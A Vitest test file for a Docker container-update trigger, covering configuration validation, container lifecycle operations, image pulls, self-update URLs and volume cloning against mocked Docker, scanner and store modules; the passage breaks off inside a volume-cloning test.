import joi from 'joi';
import {
  createFinalizeSelfUpdateHandler,
  getSelfUpdateFinalizeSecret,
  SELF_UPDATE_FINALIZE_SECRET_HEADER,
} from '../../../api/internal-self-update.js';
import { ddEnvVars } from '../../../configuration/index.js';
import log from '../../../log/index.js';
import Custom from '../../../registries/providers/custom/Custom.js';
import Hub from '../../../registries/providers/hub/Hub.js';
import * as registryStore from '../../../registry';
import * as backupStore from '../../../store/backup';
import { createMockRequest, createMockResponse } from '../../../test/helpers.js';
import { createPullStream, openPullStream } from '../../../test/pull-stream.js';
import { withContainerUpdateLocks } from '../../../updates/update-locks.js';
import { getCreatedContainerCandidate } from './created-container-candidate.js';
import Docker from './Docker.js';

const configurationValid = {
  prune: false,
  dryrun: false,
  threshold: 'all',
  mode: 'simple',
  once: true,
  auto: 'all',
  order: 100,
  autoremovetimeout: 10000,
  pulltimeout: 600000,
  pullconcurrency: 2,
  preload: false,
  preloadconcurrency: 1,
  preloadmaxcandidates: 5,
  helpercompletiontimeout: 600000,
  backupcount: 3,
  simpletitle:
    '${isDigestUpdate ? "New image available for container " + container.name + " (tag " + currentTag + ")" : "New " + container.updateKind.kind + " found for container " + container.name}',
  simplebody:
    '${isDigestUpdate ? "Container " + container.name + " running tag " + currentTag + " has a newer image available" : "Container " + container.name + " running with " + container.updateKind.kind + " " + container.updateKind.localValue + " can be updated to " + container.updateKind.kind + " " + container.updateKind.remoteValue}${container.result && container.result.link ? "\\n" + container.result.link : ""}',
  batchtitle: '${containers.length} updates available',
  resolvenotifications: false,
  securitymode: 'simple',
  digestcron: '0 8 * * *',
};

const docker = new Docker();
docker.configuration = configurationValid;
docker.log = log;

const mockGetSecurityConfiguration = vi.hoisted(() => vi.fn());
const mockGetServerConfiguration = vi.hoisted(() => vi.fn());
vi.mock('../../../configuration/index.js', async () => {
  const actual = await vi.importActual<typeof import('../../../configuration/index.js')>(
    '../../../configuration/index.js',
  );
  return {
    ...actual,
    getSecurityConfiguration: (...args: any[]) => mockGetSecurityConfiguration(...args),
    getServerConfiguration: (...args: any[]) => mockGetServerConfiguration(...args),
  };
});

const mockScanImageForVulnerabilities = vi.hoisted(() => vi.fn());
const mockVerifyImageSignature = vi.hoisted(() => vi.fn());
const mockGenerateImageSbom = vi.hoisted(() => vi.fn());
vi.mock('../../../security/scan.js', () => ({
  scanImageForVulnerabilities: mockScanImageForVulnerabilities,
  verifyImageSignature: mockVerifyImageSignature,
  generateImageSbom: mockGenerateImageSbom,
  clearDigestScanCache: vi.fn(),
  getDigestScanCacheSize: vi.fn().mockReturnValue(0),
  updateDigestScanCache: vi.fn(),
  // Mirrors the real dedup wrapper: a cache miss delegates to the scanner.
  scanImageWithDedup: vi.fn(async (options: any) => ({
    scanResult: await mockScanImageForVulnerabilities(options),
    fromCache: false,
  })),
}));

const mockGetTrivyDatabaseStatus = vi.hoisted(() => vi.fn());
vi.mock('../../../security/runtime.js', () => ({
  getTrivyDatabaseStatus: (...args: any[]) => mockGetTrivyDatabaseStatus(...args),
}));

const mockGetSchedulerScanIntervalMs = vi.hoisted(() => vi.fn());
vi.mock('../../../security/scheduler.js', () => ({
  getSchedulerScanIntervalMs: (...args: any[]) => mockGetSchedulerScanIntervalMs(...args),
}));

vi.mock('../../../store/container.js', () => ({
  getContainer: vi.fn(),
  getContainers: vi.fn(() => []),
  discardUpdateRollback: vi.fn(),
  retainUpdateRollback: vi.fn(),
  updateContainer: vi.fn((container) => container),
  cacheSecurityState: vi.fn(),
}));

vi.mock('../../../store/backup', () => ({
  insertBackup: vi.fn(),
  pruneOldBackups: vi.fn(),
  getBackupsByName: vi.fn().mockReturnValue([]),
  getBackupsForContainer: vi.fn().mockReturnValue([]),
}));

const mockRunHook = vi.hoisted(() => vi.fn());
vi.mock('../../hooks/HookRunner.js', () => ({
  runHook: mockRunHook,
}));

const mockStartHealthMonitor = vi.hoisted(() => vi.fn().mockReturnValue({ abort: vi.fn() }));
vi.mock('./HealthMonitor.js', () => ({
  startHealthMonitor: mockStartHealthMonitor,
}));

const mockInsertAudit = vi.hoisted(() => vi.fn());
vi.mock('../../../store/audit.js', () => ({
  insertAudit: (...args: any[]) => mockInsertAudit(...args),
}));

const mockAuditCounterInc = vi.hoisted(() => vi.fn());
vi.mock('../../../prometheus/audit.js', () => ({
  getAuditCounter: () => ({ inc: mockAuditCounterInc }),
}));

const mockRollbackCounterInc = vi.hoisted(() => vi.fn());
const mockGetRollbackCounter = vi.hoisted(() => vi.fn());
vi.mock('../../../prometheus/rollback.js', () => ({
  getRollbackCounter: (...args: any[]) => mockGetRollbackCounter(...args),
}));

const mockInsertOperation = vi.hoisted(() => vi.fn());
const mockUpdateOperation = vi.hoisted(() => vi.fn());
const mockGetOperationById = vi.hoisted(() => vi.fn());
const mockMarkOperationTerminal = vi.hoisted(() => vi.fn());
const mockGetInProgressOperationByContainerIdentity = vi.hoisted(() => vi.fn());
const mockGetInProgressOperationByContainerId = vi.hoisted(() => vi.fn());
const mockGetActiveOperationByContainerIdentity = vi.hoisted(() => vi.fn());
const mockGetActiveOperationByContainerId = vi.hoisted(() => vi.fn());
const mockIsOperationCancelRequested = vi.hoisted(() => vi.fn(() => false));
const mockGetRecentTerminalSucceededOperationByContainerIdentity = vi.hoisted(() =>
  vi.fn(() => undefined),
);
const mockHasOtherActiveOperationByContainerIdentity = vi.hoisted(() => vi.fn(() => false));
const MockOperationCancelledError = vi.hoisted(
  () =>
    class MockOperationCancelledError extends Error {
      readonly operationId: string;

      constructor(operationId: string) {
        super('Cancelled by operator');
        this.name = 'OperationCancelledError';
        this.operationId = operationId;
      }
    },
);
vi.mock('../../../store/update-operation.js', () => ({
  insertOperation: (...args: any[]) => mockInsertOperation(...args),
  updateOperation: (...args: any[]) => mockUpdateOperation(...args),
  getOperationById: (...args: any[]) => mockGetOperationById(...args),
  markOperationTerminal: (...args: any[]) => mockMarkOperationTerminal(...args),
  emitSelfUpdateTerminalLifecycleEvent: vi.fn(),
  getUpdateOperationActiveTtlMs: () => 1_800_000,
  getInProgressOperationByContainerIdentity: (...args: any[]) =>
    mockGetInProgressOperationByContainerIdentity(...args),
  getInProgressOperationByContainerId: (...args: any[]) =>
    mockGetInProgressOperationByContainerId(...args),
  getActiveOperationByContainerIdentity: (...args: any[]) =>
    mockGetActiveOperationByContainerIdentity(...args),
  getActiveOperationByContainerId: (...args: any[]) => mockGetActiveOperationByContainerId(...args),
  isOperationCancelRequested: (...args: any[]) => mockIsOperationCancelRequested(...args),
  getRecentTerminalSucceededOperationByContainerIdentity: (...args: any[]) =>
    mockGetRecentTerminalSucceededOperationByContainerIdentity(...args),
  hasOtherActiveOperationByContainerIdentity: (...args: any[]) =>
    mockHasOtherActiveOperationByContainerIdentity(...args),
  OperationCancelledError: MockOperationCancelledError,
}));

const mockSyncComposeFileTag = vi.hoisted(() => vi.fn().mockResolvedValue(false));
vi.mock('./compose-file-sync.js', () => ({
  syncComposeFileTag: (...args: any[]) => mockSyncComposeFileTag(...args),
}));

vi.mock('../../../registry', () => ({
  getState() {
    const dockerWatcher = {
      getId: () => 'docker.test',
      watch: () => Promise.resolve(),
      dockerApi: {
        listContainers: async () => [],
        getContainer: (id) => {
          if (id === '123456789') {
            return Promise.resolve({
              inspect: () =>
                Promise.resolve({
                  Name: '/container-name',
                  Id: '123456798',
                  State: {
                    Running: true,
                  },
                  NetworkSettings: {
                    Networks: {
                      test: {
                        Aliases: ['9708fc7b44f2', 'test'],
                      },
                    },
                  },
                }),
              stop: () => Promise.resolve(),
              remove: () => Promise.resolve(),
              start: () => Promise.resolve(),
              rename: () => Promise.resolve(),
            });
          }
          return Promise.reject(new Error('Error when getting container'));
        },
        createContainer: (container) => {
          if (container.name === 'container-name') {
            return Promise.resolve({
              start: () => Promise.resolve(),
              inspect: () =>
                Promise.resolve({
                  Id: 'new-container-id',
                  State: { Running: true, Health: { Status: 'healthy' } },
                }),
              stop: () => Promise.resolve(),
              remove: () => Promise.resolve(),
            });
          }
          return Promise.reject(new Error('Error when creating container'));
        },
        pull: (image) => {
          if (image === 'test/test:1.2.3' || image === 'my-registry/test/test:4.5.6') {
            return Promise.resolve(createPullStream());
          }
          return Promise.reject(new Error('Error when pulling image'));
        },
        getImage: (image) => ({
          remove: () => {
            if (image === 'test/test:1.2.3') {
              return Promise.resolve();
            }
            return Promise.reject(new Error('Error when removing image'));
          },
          // dockerode returns the image handle synchronously. The post-pull identity
          // binding inspects it for the manifest digest of the image actually pulled.
          inspect: () =>
            Promise.resolve({
              Id: `sha256:${'1'.repeat(64)}`,
              RepoDigests: [
                `${String(image)
                  .split('@')[0]
                  .replace(/:[^:/]+$/, '')}@sha256:${'2'.repeat(64)}`,
              ],
            }),
        }),
      },
    };
    return {
      watcher: {
        'docker.test': dockerWatcher,
        'docker.local': dockerWatcher,
      },
      registry: {
        hub: {
          getAuthPull: async () => undefined,
          normalizeImage: (image) => ({
            ...image,
            registry: {
              ...(image.registry || {}),
              name: 'hub',
            },
          }),
          getImageFullName: (image, tagOrDigest) =>
            `${image.registry.url}/${image.name}:${tagOrDigest}`,
        },
      },
    };
  },
}));

// --- Shared factories and helpers ---

/** Build a mock dockerApi for pruneImages tests */
function createPruneDockerApi(images, removeSpy = vi.fn().mockResolvedValue(undefined)) {
  return {
    listImages: vi.fn().mockResolvedValue(images),
    listContainers: vi.fn().mockResolvedValue([]),
    getImage: vi.fn().mockReturnValue({ remove: removeSpy }),
  };
}

function createPruneRegistry() {
  const registry = new Custom();
  registry.configuration = { url: 'https://ecr.example.com' };
  return registry;
}

/** Default container fixture for pruneImages tests */
function createPruneContainer(overrides = {}) {
  return {
    image: {
      registry: { name: 'custom.ecr', url: 'ecr.example.com' },
      name: 'repo',
      tag: { value: '1.0.0' },
    },
    updateKind: { kind: 'tag', localValue: '1.0.0', remoteValue: '2.0.0' },
    ...overrides,
  };
}

/** Build a container payload for trigger tests */
function createTriggerContainer(overrides = {}) {
  return {
    watcher: 'test',
    id: '123456789',
    name: 'container-name',
    image: {
      name: 'test/test',
      registry: { name: 'hub', url: 'my-registry' },
      tag: { value: '1.0.0' },
    },
    updateKind: { kind: 'tag', remoteValue: '4.5.6' },
    ...overrides,
  };
}

function createSecurityScanResult(overrides = {}) {
  return {
    scanner: 'trivy',
    image: 'my-registry/test/test:4.5.6',
    scannedAt: new Date().toISOString(),
    status: 'passed',
    blockSeverities: ['CRITICAL', 'HIGH'],
    blockingCount: 0,
    summary: {
      unknown: 0,
      low: 0,
      medium: 0,
      high: 0,
      critical: 0,
    },
    vulnerabilities: [],
    ...overrides,
  };
}

function createSignatureVerificationResult(overrides = {}) {
  return {
    verifier: 'cosign',
    image: 'my-registry/test/test:4.5.6',
    verifiedAt: new Date().toISOString(),
    status: 'verified',
    keyless: true,
    signatures: 1,
    ...overrides,
  };
}

function createSbomResult(overrides = {}) {
  return {
    generator: 'trivy',
    image: 'my-registry/test/test:4.5.6',
    generatedAt: new Date().toISOString(),
    status: 'generated',
    formats: ['spdx-json'],
    documents: {
      'spdx-json': { SPDXID: 'SPDXRef-DOCUMENT' },
    },
    ...overrides,
  };
}

function createSecurityConfiguration(overrides = {}) {
  return {
    enabled: true,
    scanner: 'trivy',
    blockSeverities: ['CRITICAL', 'HIGH'],
    trivy: { server: '', command: 'trivy', timeout: 120000 },
    signature: {
      verify: false,
      cosign: {
        command: 'cosign',
        timeout: 60000,
        key: '',
        identity: '',
        issuer: '',
      },
    },
    sbom: {
      enabled: false,
      formats: ['spdx-json'],
    },
    ...overrides,
  };
}

/** Spy on all Docker methods needed for trigger flow (non-dryrun, non-running) */
function stubTriggerFlow(opts = {}) {
  const { running = false, autoRemove = false, inspectOverrides = {} } = opts;

  const waitSpy = vi.fn().mockResolvedValue();
  vi.spyOn(docker, 'getCurrentContainer').mockResolvedValue({
    inspect: () => Promise.resolve(),
    remove: vi.fn(),
    stop: () => Promise.resolve(),
    rename: vi.fn().mockResolvedValue(undefined),
    start: vi.fn().mockResolvedValue(undefined),
    wait: waitSpy,
  });
  vi.spyOn(docker, 'inspectContainer').mockResolvedValue({
    Name: '/container-name',
    Id: '123',
    State: { Running: running },
    Config: {},
    HostConfig: { ...(autoRemove ? { AutoRemove: true } : {}) },
    NetworkSettings: { Networks: {} },
    ...inspectOverrides,
  });
  const pruneImagesSpy = vi.spyOn(docker, 'pruneImages').mockResolvedValue();
  vi.spyOn(docker, 'pullImage').mockResolvedValue();
  vi.spyOn(docker, 'cloneContainer').mockReturnValue({ name: 'container-name' });
  vi.spyOn(docker, 'stopContainer').mockResolvedValue();
  vi.spyOn(docker, 'removeContainer').mockResolvedValue();
  vi.spyOn(docker, 'createContainer').mockResolvedValue({
    start: vi.fn(),
    inspect: vi.fn().mockResolvedValue({
      Id: 'new-container-id',
      State: { Running: true, Health: { Status: 'healthy' } },
    }),
    stop: vi.fn().mockResolvedValue(undefined),
    remove: vi.fn().mockResolvedValue(undefined),
  });
  vi.spyOn(docker, 'startContainer').mockResolvedValue();
  const removeImageSpy = vi.spyOn(docker, 'removeImage').mockResolvedValue();

  return { waitSpy, removeImageSpy, pruneImagesSpy };
}

/** Create a mock log with common methods */
function createMockLog(...methods) {
  const mockLog = {};
  for (const m of methods) {
    mockLog[m] = vi.fn();
  }
  return mockLog;
}

beforeEach(async () => {
  vi.resetAllMocks();
  docker.configuration = configurationValid;
  // The update-concurrency semaphore is created lazily and cached per
  // instance (so it can bound concurrency across separate trigger() calls,
  // not just within one triggerBatch()) — reset it whenever configuration
  // is reset so a test that sets `concurrency` doesn't inherit a semaphore
  // sized by whatever ran before it against this shared `docker` instance.
  docker.updateSemaphore = undefined;
  docker.log = log;
  docker.selfUpdateOrchestrator.resolveSelfContainerIdentity = vi.fn().mockResolvedValue({
    id: '123456789',
    name: 'container-name',
  });
  mockGetServerConfiguration.mockReturnValue({ port: 3000 });
  mockGetTrivyDatabaseStatus.mockResolvedValue(undefined);
  mockGetSchedulerScanIntervalMs.mockReturnValue(86_400_000);
  mockGetSecurityConfiguration.mockReturnValue({
    enabled: false,
    scanner: '',
    blockSeverities: ['CRITICAL', 'HIGH'],
    trivy: {
      server: '',
      command: 'trivy',
      timeout: 120000,
    },
    signature: {
      verify: false,
      cosign: {
        command: 'cosign',
        timeout: 60000,
        key: '',
        identity: '',
        issuer: '',
      },
    },
    sbom: {
      enabled: false,
      formats: ['spdx-json'],
    },
  });
  mockScanImageForVulnerabilities.mockResolvedValue({
    ...createSecurityScanResult(),
  });
  mockVerifyImageSignature.mockResolvedValue({
    ...createSignatureVerificationResult(),
  });
  mockGenerateImageSbom.mockResolvedValue({
    ...createSbomResult(),
  });
  mockGetRollbackCounter.mockReturnValue({ inc: mockRollbackCounterInc });
  mockInsertOperation.mockImplementation((operation) => ({
    id: operation.id || 'op-1',
    status: operation.status || 'in-progress',
    phase: operation.phase || 'prepare',
    createdAt: operation.createdAt || new Date().toISOString(),
    updatedAt: new Date().toISOString(),
    ...operation,
  }));
  mockUpdateOperation.mockImplementation((id, patch = {}) => ({ id, ...patch }));
  mockGetInProgressOperationByContainerIdentity.mockReturnValue(undefined);
});

test('the update gate reads the scanner database fresh, not from the last few minutes', async () => {
  mockGetTrivyDatabaseStatus.mockResolvedValue({ updatedAt: '2026-07-12T01:00:00.000Z' });

  await expect(docker.getSecurityGate().scanCache.getTrivyDbUpdatedAt?.()).resolves.toBe(
    '2026-07-12T01:00:00.000Z',
  );
  expect(mockGetTrivyDatabaseStatus).toHaveBeenCalledWith({ fresh: true });
});

test('getSelfUpdateFinalizeUrl should keep loopback finalize callbacks on plain HTTP even when public TLS is enabled', () => {
  mockGetServerConfiguration.mockReturnValue({
    port: 3443,
    tls: { enabled: true },
  });

  expect(docker.getSelfUpdateFinalizeUrl()).toBe(
    'http://127.0.0.1:3443/api/v1/internal/self-update/finalize',
  );
});

test('getSelfUpdateFinalizeUrl should throw when server port is missing', () => {
  mockGetServerConfiguration.mockReturnValue({});

  expect(() => docker.getSelfUpdateFinalizeUrl()).toThrow(
    'Self-update finalize URL requires a valid server port; got undefined',
  );
});

test('getSelfUpdateFinalizeUrl should throw when server port is invalid', () => {
  mockGetServerConfiguration.mockReturnValue({
    port: 0,
  });

  expect(() => docker.getSelfUpdateFinalizeUrl()).toThrow(
    'Self-update finalize URL requires a valid server port; got 0',
  );
});

// --- Configuration validation ---

test('validateConfiguration should return validated configuration when valid', async () => {
  const validatedConfiguration = docker.validateConfiguration(configurationValid);
  expect(validatedConfiguration).toStrictEqual(configurationValid);
});

test('validateConfiguration accepts a liveness window and rejects a negative one', async () => {
  expect(
    docker.validateConfiguration({ ...configurationValid, livenesswindow: 30000 }).livenesswindow,
  ).toBe(30000);
  expect(() => docker.validateConfiguration({ ...configurationValid, livenesswindow: -1 })).toThrow(
    joi.ValidationError,
  );
});

test('getRollbackConfig passes the action liveness window to the rollback monitor', () => {
  const originalRollbackMonitor = docker.rollbackMonitor;
  const originalConfiguration = docker.configuration;
  const getConfig = vi.fn().mockReturnValue({});
  docker.rollbackMonitor = { getConfig };
  docker.configuration = { ...originalConfiguration, livenesswindow: 20000 };
  const container = createTriggerContainer();

  try {
    docker.getRollbackConfig(container);
    expect(getConfig).toHaveBeenCalledWith(container, 20000);
  } finally {
    docker.rollbackMonitor = originalRollbackMonitor;
    docker.configuration = originalConfiguration;
  }
});

test('validateConfiguration should throw error when invalid', async () => {
  const configuration = {
    url: 'git://xxx.com',
  };
  expect(() => {
    docker.validateConfiguration(configuration);
  }).toThrowError(joi.ValidationError);
});

// --- getWatcher ---

test('getWatcher should return watcher responsible for a container', async () => {
  expect(
    docker
      .getWatcher({
        watcher: 'test',
      })
      .getId(),
  ).toEqual('docker.test');
});

test('getWatcher should throw when the watcher reference does not exist', async () => {
  expect(() =>
    docker.getWatcher({
      id: 'missing-id',
      watcher: 'missing',
    }),
  ).toThrowError('No watcher found for container');
});

test('getWatcher should resolve agent-prefixed watcher ids', async () => {
  const getStateSpy = vi.spyOn(registryStore, 'getState').mockReturnValue({
    watcher: {
      'edge-agent.docker.test': {
        getId: () => 'edge-agent.docker.test',
        dockerApi: {},
      },
    },
  } as any);

  try {
    expect(
      docker.getWatcher({
        agent: 'edge-agent',
        watcher: 'test',
      }),
    ).toMatchObject({
      getId: expect.any(Function),
    });
    expect(docker.getWatcher({ agent: 'edge-agent', watcher: 'test' }).getId()).toBe(
      'edge-agent.docker.test',
    );
    expect(getStateSpy).toHaveBeenCalled();
  } finally {
    getStateSpy.mockRestore();
  }
});

test('getWatcher should include container name when id is missing', async () => {
  vi.spyOn(registryStore, 'getState').mockReturnValue({ watcher: {} } as any);

  expect(() =>
    docker.getWatcher({
      name: 'named-only',
      watcher: 'missing',
    }),
  ).toThrowError('No watcher found for container named-only (docker.missing)');
});

test('getWatcher should fall back to unknown when id and name are absent', async () => {
  vi.spyOn(registryStore, 'getState').mockReturnValue({ watcher: {} } as any);

  expect(() => docker.getWatcher({ watcher: 'missing' })).toThrowError(
    'No watcher found for container unknown (docker.missing)',
  );
});

// --- getCurrentContainer ---

test('getCurrentContainer should return container from dockerApi', async () => {
  await expect(
    docker.getCurrentContainer(docker.getWatcher({ watcher: 'test' }).dockerApi, {
      id: '123456789',
    }),
  ).resolves.not.toBeUndefined();
});

test('getCurrentContainer should throw error when error occurs', async () => {
  await expect(
    docker.getCurrentContainer(docker.getWatcher({ watcher: 'test' }).dockerApi, { id: 'unknown' }),
  ).rejects.toThrowError('Error when getting container');
});

// --- inspectContainer ---

test('inspectContainer should return container details from dockerApi', async () => {
  await expect(
    docker.inspectContainer({ inspect: () => Promise.resolve({}) }, log),
  ).resolves.toEqual({});
});

test('inspectContainer should throw error when error occurs', async () => {
  await expect(
    docker.inspectContainer({ inspect: () => Promise.reject(new Error('No container')) }, log),
  ).rejects.toThrowError('No container');
});

// --- Container operations: stop, remove, wait, start (parametric) ---

describe.each([
  {
    method: 'stopContainer',
    action: 'stop',
    args: (stub) => [stub, 'name', 'id', log],
  },
  {
    method: 'removeContainer',
    action: 'remove',
    args: (stub) => [stub, 'name', 'id', log],
  },
  {
    method: 'waitContainerRemoved',
    action: 'wait',
    args: (stub) => [stub, 'name', 'id', log],
  },
  {
    method: 'startContainer',
    action: 'start',
    args: (stub) => [stub, 'name', log],
  },
])('$method', ({ method, action, args }) => {
  test('should resolve when successful', async () => {
    const stub = { [action]: () => Promise.resolve() };
    await expect(docker[method](...args(stub))).resolves.toBeUndefined();
  });

  test('should throw error when error occurs', async () => {
    const stub = { [action]: () => Promise.reject(new Error('No container')) };
    await expect(docker[method](...args(stub))).rejects.toThrowError('No container');
  });
});

// --- createContainer ---

test('createContainer should stop container from dockerApi', async () => {
  await expect(
    docker.createContainer(
      docker.getWatcher({ watcher: 'test' }).dockerApi,
      { name: 'container-name' },
      'name',
      log,
    ),
  ).resolves.not.toBeUndefined();
});

test('createContainer should throw error when error occurs', async () => {
  await expect(
    docker.createContainer(
      docker.getWatcher({ watcher: 'test' }).dockerApi,
      { name: 'ko' },
      'name',
      log,
    ),
  ).rejects.toThrowError('Error when creating container');
});

test('createContainer should stringify non-object errors in warning logs', async () => {
  const dockerApi = {
    createContainer: vi.fn().mockRejectedValue(Symbol('create failed')),
    getNetwork: vi.fn(),
  };
  const logContainer = createMockLog('info', 'warn');

  await expect(
    docker.createContainer(dockerApi as any, { name: 'ko' }, 'name', logContainer as any),
  ).rejects.toBeTypeOf('symbol');

  expect(logContainer.warn).toHaveBeenCalledWith(
    'Error when creating container name (Symbol(create failed))',
  );
});

test('createContainer should connect additional networks after create', async () => {
  const connect = vi.fn().mockResolvedValue(undefined);
  const getNetwork = vi.fn().mockReturnValue({ connect });
  const createContainer = vi.fn().mockResolvedValue({
    start: () => Promise.resolve(),
  });
  const logContainer = createMockLog('info', 'warn');

  const containerToCreate = {
    name: 'container-name',
    HostConfig: {
      NetworkMode: 'cloud_default',
    },
    NetworkingConfig: {
      EndpointsConfig: {
        cloud_default: { Aliases: ['container-name'] },
        postgres_default: { Aliases: ['container-name'] },
        valkey_default: { Aliases: ['container-name'] },
      },
    },
  };

  await docker.createContainer(
    { createContainer, getNetwork },
    containerToCreate,
    'container-name',
    logContainer,
  );

  expect(createContainer).toHaveBeenCalledWith({
    name: 'container-name',
    HostConfig: {
      NetworkMode: 'cloud_default',
    },
    NetworkingConfig: {
      EndpointsConfig: {
        cloud_default: { Aliases: ['container-name'] },
      },
    },
  });
  expect(getNetwork).toHaveBeenCalledTimes(2);
  expect(getNetwork).toHaveBeenCalledWith('postgres_default');
  expect(getNetwork).toHaveBeenCalledWith('valkey_default');
  expect(connect).toHaveBeenCalledTimes(2);
  expect(connect).toHaveBeenCalledWith({
    Container: 'container-name',
    EndpointConfig: { Aliases: ['container-name'] },
  });
});

test('pullAndBindSpecialUpdateImage pulls the image then binds its identity', async () => {
  const pull = vi.spyOn(docker, 'pullImage').mockResolvedValue(undefined);
  const bind = vi
    .spyOn(docker, 'bindPulledImageIdentity')
    .mockResolvedValue({ imageIdentity: 'test/test:1.2.3@sha256:abc' });
  const dockerApi = {};
  const container = { name: 'drydock' };
  const log = { info: vi.fn(), warn: vi.fn() };

  const result = await docker.pullAndBindSpecialUpdateImage(
    { dockerApi, auth: 'a', newImage: 'test/test:1.2.3' },
    container,
    log,
  );

  expect(pull).toHaveBeenCalledWith(dockerApi, 'a', 'test/test:1.2.3', log, container);
  expect(bind).toHaveBeenCalledWith(dockerApi, 'test/test:1.2.3', container, log);
  expect(result).toEqual({ imageIdentity: 'test/test:1.2.3@sha256:abc' });
  pull.mockRestore();
  bind.mockRestore();
});

// --- pullImage ---

test('pull should pull image from dockerApi', async () => {
  await expect(
    docker.pullImage(
      docker.getWatcher({ watcher: 'test' }).dockerApi,
      undefined,
      'test/test:1.2.3',
      log,
    ),
  ).resolves.toBeUndefined();
});

test('pull should throw error when error occurs', async () => {
  await expect(
    docker.pullImage(
      docker.getWatcher({ watcher: 'test' }).dockerApi,
      undefined,
      'test/test:unknown',
      log,
    ),
  ).rejects.toThrowError('Error when pulling image');
});

test('pull should emit progress logs from pull progress events', async () => {
  const dockerApi = {
    pull: vi.fn(async () =>
      createPullStream(
        { id: 'layer-1', status: 'Downloading', progressDetail: { current: 50, total: 100 } },
        { id: 'layer-1', status: 'Download complete' },
      ),
    ),
  };
  const logContainer = createMockLog('info', 'warn', 'debug');

  await docker.pullImage(dockerApi, undefined, 'test/test:1.2.3', logContainer);

  expect(logContainer.debug).toHaveBeenCalledWith(
    expect.stringContaining('Pull progress for test/test:1.2.3'),
  );
  expect(logContainer.info).toHaveBeenCalledWith('Image test/test:1.2.3 pulled with success');
});

test('pull should throw error when the pull stream fails', async () => {
  const dockerApi = {
    pull: vi.fn(async () => {
      const stream = openPullStream();
      setImmediate(() => stream.destroy(new Error('Pull progress failed')));
      return stream;
    }),
  };
  const logContainer = createMockLog('info', 'warn', 'debug');

  await expect(
    docker.pullImage(dockerApi, undefined, 'test/test:1.2.3', logContainer),
  ).rejects.toThrowError('Pull progress failed');
});

// --- removeImage ---

test('removeImage should pull image from dockerApi', async () => {
  await expect(
    docker.removeImage(docker.getWatcher({ watcher: 'test' }).dockerApi, 'test/test:1.2.3', log),
  ).resolves.toBeUndefined();
});

test('removeImage should throw error when error occurs', async () => {
  await expect(
    docker.removeImage(docker.getWatcher({ watcher: 'test' }).dockerApi, 'test/test:unknown', log),
  ).rejects.toThrowError('Error when removing image');
});

// --- cloneContainer ---

test('clone should clone an existing container spec', async () => {
  const clone = docker.cloneContainer(
    {
      Name: '/test',
      Id: '123456789',
      HostConfig: { a: 'a', b: 'b' },
      Config: { configA: 'a', configB: 'b' },
      NetworkSettings: {
        Networks: {
          test: { Aliases: ['9708fc7b44f2', 'test'] },
        },
      },
    },
    'test/test:2.0.0',
  );
  expect(clone).toEqual({
    HostConfig: { a: 'a', b: 'b' },
    Image: 'test/test:2.0.0',
    configA: 'a',
    configB: 'b',
    name: 'test',
    NetworkingConfig: {
      EndpointsConfig: {
        test: { Aliases: ['9708fc7b44f2', 'test'] },
      },
    },
  });
});

describe('cloneContainer anonymous volumes', () => {
  const baseSpec = {
    Name: '/db',
    Id: 'abc',
    NetworkSettings: { Networks: {} },
  };

  test('should rebind anonymous volumes by name at the same destination', () => {
    const hostConfig = { Binds: null };
    const clone = docker.cloneContainer(
      {
        ...baseSpec,
        HostConfig: hostConfig,
        Config: { Volumes: { '/data': {}, '/ro': {} } },
        Mounts: [
          { Type: 'volume', Name: 'a'.repeat(64), Destination: '/data', RW: true },
          { Type: 'volume', Name: 'b'.repeat(64), Destination: '/ro', RW: false },
        ],
      },
      'test/test:2.0.0',
    );
    expect(clone.HostConfig.Binds).toEqual([`${'a'.repeat(64)}:/data`, `${'b'.repeat(64)}:/ro:ro`]);
    // source inspect spec stays untouched for rollback reuse
    expect(hostConfig).toEqual({ Binds: null });
  });

  test('should not duplicate volumes already covered by binds or mounts', () => {
    const clone = docker.cloneContainer(
      {
        ...baseSpec,
        HostConfig: {
          Binds: ['myvol:/named', '/host/path:/bound:ro'],
          Mounts: [{ Type: 'volume', Source: 'other', Target: '/mounted' }],
        },
        Config: { Volumes: { '/named': {}, '/bound': {}, '/mounted': {}, '/data': {} } },
        Mounts: [
          { Type: 'volume', Name: 'myvol', Destination: '/named', RW: true },
          { Type: 'bind', Source: '/host/path', Destination: '/bound', RW: false },
          { Type: 'volume', Name: 'other', Destination: '/mounted', RW: true },
          { Type: 'volume', Name: 'c'.repeat(64), Destination: '/data', RW: true },
        ],
      },
      'test/test:2.0.0',
    );
    expect(clone.HostConfig.Binds).toEqual([
      'myvol:/named',
      '/host/path:/bound:ro',
      `${'c'.repeat(64)}:/data`,
    ]);
  });

  const destinationsOf = (hostConfig) => [
    ...(hostConfig.Binds ?? []).map((bind) => bind.split(':')[1].replace(/\/+$/, '')),
    ...(hostConfig.Mounts ?? []).map((mount) => mount.Target.replace(/\/+$/, '')),
  ];

  test('should not duplicate a named bind written with a trailing slash', () => {
    const clone = docker.cloneContainer(
      {
        ...baseSpec,
        HostConfig: { Binds: ['dbdata:/data/'] },
        Config: { Volumes: { '/data': {} } },
        Mounts: [{ Type: 'volume', Name: 'dbdata', Destination: '/data', RW: true }],
      },
      'test/test:2.0.0',
    );
    expect(clone.HostConfig.Binds).toEqual(['dbdata:/data/']);
    expect(new Set(destinationsOf(clone.HostConfig)).size).toBe(1);
  });

  test('should not duplicate a mount target written with a trailing slash', () => {
    const clone = docker.cloneContainer(
      {
        ...baseSpec,
        HostConfig: { Mounts: [{ Type: 'volume', Source: 'dbdata', Target: '/data/' }] },
        Config: { Volumes: { '/data': {} } },
        Mounts: [{ Type: 'volume', Name: 'dbdata', Destination: '/data', RW: true }],
      },
      'test/test:2.0.0',
    );
    expect(clone.HostConfig.Binds).toBeUndefined();
    expect(destinationsOf(clone.HostConfig)).toEqual(['/data']);
  });

  test('should match a Config.Volumes key with a trailing slash', () => {
    const clone = docker.cloneContainer(
      {
        ...baseSpec,
        HostConfig: {},
        Config: { Volumes: { '/data/': {} } },
        Mounts: [{ Type: 'volume', Name: 'd'.repeat(64), Destination: '/data', RW: true }],
      },
      'test/test:2.0.0',
    );
    expect(clone.HostConfig.Binds).toEqual([`${'d'.repeat(64)}:/data`]);
  });

  test('should fill Source on a source-less volume mount and keep its options', () => {
    const hostConfig = {
      Mounts: [
        { Type: 'volume', Target: '/data', ReadOnly: true, VolumeOptions: { NoCopy: true } },
        { Type: 'tmpfs', Target: '/tmp' },
      ],
    };
    const clone = docker.cloneContainer(
      {
        ...baseSpec,
        HostConfig: hostConfig,
        Config: { Volumes: { '/data': {} } },
        Mounts: [{ Type: 'volume', Name: 'e'.repeat(64), Destination: '/data', RW: false }],
      },
